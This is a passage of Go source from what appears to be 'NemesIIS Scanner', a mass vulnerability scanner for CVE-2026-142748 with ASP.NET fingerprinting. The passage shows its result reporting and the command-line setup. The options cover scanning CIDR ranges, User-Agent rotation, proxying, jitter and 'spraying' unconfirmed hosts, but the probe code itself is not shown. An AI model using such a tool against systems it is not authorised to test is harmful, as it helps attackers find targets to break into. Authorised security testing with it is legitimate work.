		return nil, err
	}
	return &urlWriter{f: f}, nil
}

func (w *urlWriter) Write(u string) {
	if w == nil || w.f == nil || u == "" {
		return
	}
	w.mu.Lock()
	fmt.Fprintln(w.f, u)
	w.mu.Unlock()
}

func (w *urlWriter) Close() {
	if w != nil && w.f != nil {
		w.f.Close()
	}
}

type reporter struct {
	mu      sync.Mutex
	jsonLog *slog.Logger
	verbose bool
	urls    *urlWriter
}

func newReporter(urlPath, jsonPath string, verbose bool) (*reporter, error) {
	r := &reporter{verbose: verbose}
	if jsonPath != "" {
		f, err := os.OpenFile(jsonPath, os.O_CREATE|os.O_APPEND|os.O_WRONLY, 0644)
		if err != nil {
			return nil, err
		}
		r.jsonLog = slog.New(slog.NewJSONHandler(f, &slog.HandlerOptions{Level: slog.LevelInfo}))
	}
	uw, err := newURLWriter(urlPath)
	if err != nil {
		return nil, err
	}
	r.urls = uw
	return r, nil
}

func (r *reporter) Close() {
	r.urls.Close()
}

func (r *reporter) Emit(res Result, p *progress) {
	if r.jsonLog != nil {
		b, _ := json.Marshal(res)
		r.jsonLog.Info("result", "data", json.RawMessage(b))
	}

	var lines []string

	if res.ASPNET != nil && res.ASPNET.Detected {
		lines = append(lines, fmt.Sprintf("%s ASP.NET %s %s",
			colorize(colorGreen, "[+]"),
			colorize(colorBold, res.URL),
			colorize(colorDim, fmt.Sprintf("(confidence %d%%)", res.ASPNET.Confidence))))
		if r.verbose {
			for _, e := range res.ASPNET.Evidence {
				lines = append(lines, fmt.Sprintf("    %s=%s %s",
					colorize(colorDim, e.Kind),
					colorize(colorBold, e.Value),
					colorize(colorDim, fmt.Sprintf("(w=%d, %s)", e.Weight, e.Source))))
			}
		}
	}

	if res.Nemes != nil && res.Nemes.Vulnerable {
		lines = append(lines, fmt.Sprintf("%s VULNERABLE %s %s",
			colorize(colorRed+colorBold, "[!]"),
			colorize(colorBold, res.URL),
			colorize(colorDim, "(CVE-2026-142748)")))
		if r.verbose {
			lines = append(lines, fmt.Sprintf("    %s=%s %s=%s %s=%s",
				colorize(colorDim, "winsxs"),
				colorize(colorBold, res.Nemes.WinSxS),
				colorize(colorDim, "marker"),
				colorize(colorBold, res.Nemes.Marker),
				colorize(colorDim, "attempts"),
				colorize(colorBold, strconv.Itoa(res.Nemes.Attempts))))
		}
	}

	for _, l := range lines {
		if p != nil {
			p.Println(l)
		} else {
			fmt.Println(l)
		}
	}

	if res.URL != "" {
		r.urls.Write(res.URL)
	}
}

func main() {
	var cfg Config
	flag.StringVar(&cfg.Mode, "mode", "full", "aspnet | nemesiis | full")
	flag.IntVar(&cfg.Threads, "t", 100, "concurrent target scans")
	flag.DurationVar(&cfg.Timeout, "timeout", 2*time.Second, "per-request timeout (e.g. 1s, 500ms)")
	flag.IntVar(&cfg.Retries, "retries", 1, "retry attempts on transient failure")
	flag.DurationVar(&cfg.RetryBase, "retry-base", 300*time.Millisecond, "initial retry delay")
	flag.DurationVar(&cfg.Jitter, "jitter", 0, "max random delay per request")
	flag.DurationVar(&cfg.RateLimit, "rate", 0, "min interval between requests per host")
	flag.BoolVar(&cfg.RotateUA, "rotate-ua", false, "rotate User-Agent per request")
	flag.StringVar(&cfg.Proxy, "proxy", "", "http:// or https:// proxy URL")
	flag.BoolVar(&cfg.VerifyTLS, "verify-tls", false, "verify TLS certificates")
	flag.StringVar(&cfg.Output, "o", "", "write raw URLs to this file (one per line)")
	flag.StringVar(&cfg.JSONOutput, "json", "", "JSONL output file (full structured records)")
	flag.BoolVar(&cfg.Verbose, "v", false, "print evidence details")
	flag.BoolVar(&cfg.Quiet, "quiet", false, "suppress banner and summary")
	flag.BoolVar(&cfg.NoColor, "no-color", false, "disable ANSI colors")
	flag.IntVar(&cfg.MinConfidence, "min-confidence", 60, "ASP.NET confidence threshold")
	flag.BoolVar(&cfg.ForceNemesIIS, "force-nemesiis", false, "spray even without ASP.NET confirmation")
	fileInput := flag.String("f", "", "file with hosts/URLs/CIDRs/ranges")
	flag.Parse()

	noColor = cfg.NoColor

	if cfg.Mode != "aspnet" && cfg.Mode != "nemesiis" && cfg.Mode != "full" {
		fmt.Fprintf(os.Stderr, "%s invalid -mode %q\n", colorize(colorRed, "[-]"), cfg.Mode)
		os.Exit(2)
	}

	inputs := flag.Args()
	if *fileInput != "" {
		inputs = append(inputs, *fileInput)
	}
	if len(inputs) == 0 {
		fmt.Fprintf(os.Stderr, "%s no inputs provided\n", colorize(colorRed, "[-]"))
		flag.Usage()
		os.Exit(2)
	}

	targets := expandInputs(inputs)
	if len(targets) == 0 {
		fmt.Fprintf(os.Stderr, "%s no targets after expansion\n", colorize(colorRed, "[-]"))
		os.Exit(2)
	}

	log := slog.New(slog.NewTextHandler(os.Stderr, &slog.HandlerOptions{
		Level: func() slog.Level {
			if cfg.Verbose {
				return slog.LevelDebug
			}
			return slog.LevelInfo
		}(),
	}))
	if cfg.Quiet {
		log = slog.New(slog.NewTextHandler(io.Discard, nil))
	}

	ctr := &counters{}
	scanner, err := newScanner(&cfg, log, ctr)
	if err != nil {
		fmt.Fprintf(os.Stderr, "%s %v\n", colorize(colorRed, "[-]"), err)
		os.Exit(1)
	}

	rep, err := newReporter(cfg.Output, cfg.JSONOutput, cfg.Verbose)
	if err != nil {
		fmt.Fprintf(os.Stderr, "%s %v\n", colorize(colorRed, "[-]"), err)
		os.Exit(1)
	}
	defer rep.Close()

	if !cfg.Quiet {
		fmt.Printf("%s %s\n",
			colorize(colorBold+colorRed, "NemesIIS Scanner"),
			colorize(colorDim, "- CVE-2026-142748 + ASP.NET fingerprinting"))
		fmt.Printf("%s\n\n", colorize(colorYellow+colorBold, "  by K3ysTr0K3R"))
		fmt.Printf("  %s  %s  %s  %s\n\n",
			field("mode", cfg.Mode),
			field("targets", strconv.Itoa(len(targets))),
			field("threads", strconv.Itoa(cfg.Threads)),
			field("timeout", cfg.Timeout.String()))
	}

	sigCtx, stop := signal.NotifyContext(context.Background(), os.Interrupt, syscall.SIGTERM)
	defer stop()

	p := newProgress(int64(len(targets)), ctr)
	p.Start()

	g, gCtx := errgroup.WithContext(sigCtx)
	g.SetLimit(cfg.Threads)

	for _, t := range targets {
		t := t
		g.Go(func() error {
			if gCtx.Err() != nil {
				return nil
			}
			res := scanner.scanTarget(gCtx, t)
			rep.Emit(res, p)
			return nil
		})
	}

	if err := g.Wait(); err != nil && !errors.Is(err, context.Canceled) {
		log.Error("scan", "err", err)
	}
	p.Stop()

	if sigCtx.Err() != nil && !cfg.Quiet {
		fmt.Printf("%s interrupted; partial results preserved\n",
			colorize(colorYellow, "[!]"))
	}
}
